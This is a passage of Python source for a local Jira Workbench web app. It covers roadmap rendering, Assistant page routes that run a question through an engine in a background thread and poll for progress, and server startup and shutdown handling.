            warning = "Some board rank data is unavailable; unranked tasks use issue-key order. Refresh the cached boards."
        if not board_entry.get("predicate"):
            warning = "This board filter cannot be evaluated locally; only explicitly cached board issues are shown."
        if unavailable_selection:
            selection_warning = "Some selected versions are unavailable; choose unreleased, unarchived versions or All versions."
            warning = f"{warning} {selection_warning}" if warning else selection_warning
        roadmap = (
            Roadmap(roots=[], count=0) if selected_versions and not eligible_selection
            else build_roadmap(items, board_entry, include_done=include_done, versions=eligible_selection)
        )
        return render_roadmap_page(
            jira_boards, selected, roadmap,
            include_done=include_done, warning=warning,
            version_choices=sorted(version_choices, key=str.casefold), selected_versions=selected_versions,
        )

    @app.get("/assistant", response_class=HTMLResponse)
    def assistant_page(
        response: Response, conversation: str | None = None, flash: str | None = None, flash_kind: str | None = None
    ) -> str:
        response.headers["Content-Security-Policy"] = ASSISTANT_PAGE_CSP
        stored = _assistant_conversations.get(conversation) if conversation else None
        return render_assistant_page(
            conversation if stored else None, stored, flash=flash, flash_kind=flash_kind
        )

    @app.get("/assistant/poll")
    def get_assistant_poll(conversation: str) -> dict[str, Any]:
        # JSON only, no HTML -- used solely by ASSISTANT_POLL_SCRIPT's own
        # fetch() loop while a turn is running. An unknown id (e.g. the
        # server restarted mid-conversation -- the store is in-memory
        # only) reports "done" so the poller stops rather than looping
        # forever against an id that will never resolve.
        stored = _assistant_conversations.get(conversation)
        if stored is None:
            return {"status": "done", "steps": []}
        return {"status": stored["status"], "steps": stored["steps"]}

    @app.post("/assistant", dependencies=[Depends(_require_same_origin)])
    def post_assistant(
        engine: str = Form(...), question: str = Form(...), conversation: str = Form("")
    ) -> RedirectResponse:
        question = question.strip()
        # Cheap, free-of-a-subprocess validation up front -- assistant.ask_streaming
        # checks these too, but doing it here means a plainly invalid
        # request gets an immediate flash instead of a "running" page that
        # resolves to an error a second later.
        if engine not in ASSISTANT_ENGINES:
            return RedirectResponse(url=f"/assistant?{urlencode({'flash': f'unknown engine: {engine!r}', 'flash_kind': 'error'})}", status_code=303)
        if not question:
            return RedirectResponse(url=f"/assistant?{urlencode({'flash': 'question must not be empty', 'flash_kind': 'error'})}", status_code=303)

        stored = _assistant_conversations.get(conversation) if conversation else None
        resuming = bool(stored) and stored["engine"] == engine
        resume_id = stored.get("engine_session_id") if resuming and stored else None
        prior_turns = stored["turns"] if resuming and stored else []

        # The conversation id in the URL is always locally minted, never
        # the engine's own session/thread id -- see the "Show live
        # progress on the Assistant page" plan. This is what lets this
        # route redirect immediately, before the engine has produced
        # anything at all: it never has to wait to learn an id from the
        # subprocess.
        new_conversation_id = uuid.uuid4().hex
        entry: dict[str, Any] = {
            "engine": engine,
            "status": "running",
            "steps": [],
            "turns": prior_turns,
            # Starts as the session being resumed (if any), not None: a
            # failed resumed turn must keep pointing at that session, or the
            # next question on this conversation would silently start a
            # fresh engine session and lose the earlier context.
            "engine_session_id": resume_id,
            "error": None,
        }
        with _assistant_conversations_lock:
            _assistant_conversations[new_conversation_id] = entry

        def on_step(step: str) -> None:
            entry["steps"].append(step)

        def run() -> None:
            # Always settle the entry: an exception here (engine crash, I/O
            # error) would otherwise leave it "running" forever, with the
            # page polling indefinitely and nothing saved.
            try:
                result = assistant_ask_streaming(engine, jira_dir, question, resume_id=resume_id, on_step=on_step)
                if result.error:
                    entry["error"] = result.error
                else:
                    entry["turns"] = [*entry["turns"], {"question": question, "answer": result.answer}]
                    entry["engine_session_id"] = result.session_id or resume_id
            except Exception as exc:  # noqa: BLE001 -- reported on the page, not raised in a daemon thread
                entry["error"] = f"assistant failed: {exc}"
            finally:
                entry["status"] = "done"
                _save_assistant_conversations(jira_dir, _assistant_conversations, _assistant_conversations_lock)

        threading.Thread(target=run, daemon=True).start()
        return RedirectResponse(url=f"/assistant?{urlencode({'conversation': new_conversation_id})}", status_code=303)

    return app


class _AnnouncingServer(uvicorn.Server):
    """uvicorn's Server, announcing shutdown the moment Ctrl+C (or SIGTERM)
    arrives. serve() runs uvicorn at log_level="warning", which hides
    uvicorn's own INFO "Shutting down" line, and graceful shutdown can take
    a moment while open connections drain."""

    def handle_exit(self, sig: int, frame: FrameType | None) -> None:
        if not self.should_exit:
            print("\nShutting down Jira Workbench... (Ctrl+C again to force)", flush=True)
        elif sig == signal.SIGINT and not self.force_exit:
            print("Forcing shutdown...", flush=True)
        super().handle_exit(sig, frame)


def serve(
    jira_dir: Path,
    host: str,
    port: int,
    config: WorkbenchConfig | None = None,
    config_path: Path | None = None,
    *,
    background_sync: Any | None = None,
) -> None:
    app = create_app(
        jira_dir, config if config is not None else WorkbenchConfig(), config_path, background_sync=background_sync
    )
    print(f"Serving Jira Workbench at http://{host}:{port} (Ctrl+C to stop)", flush=True)
    if background_sync is not None:
        background_sync.start()
    server = _AnnouncingServer(uvicorn.Config(app, host=host, port=int(port), log_level="warning"))
    try:
        server.run()
    except KeyboardInterrupt:
        # Uvicorn may replay SIGINT after graceful shutdown; asyncio.Runner
        # converts it to KeyboardInterrupt after cancelling its main task.
        pass
    finally:
        if background_sync is not None:
            print("Stopping background refresh...", flush=True)
            background_sync.stop()
        print("Jira Workbench stopped.", flush=True)
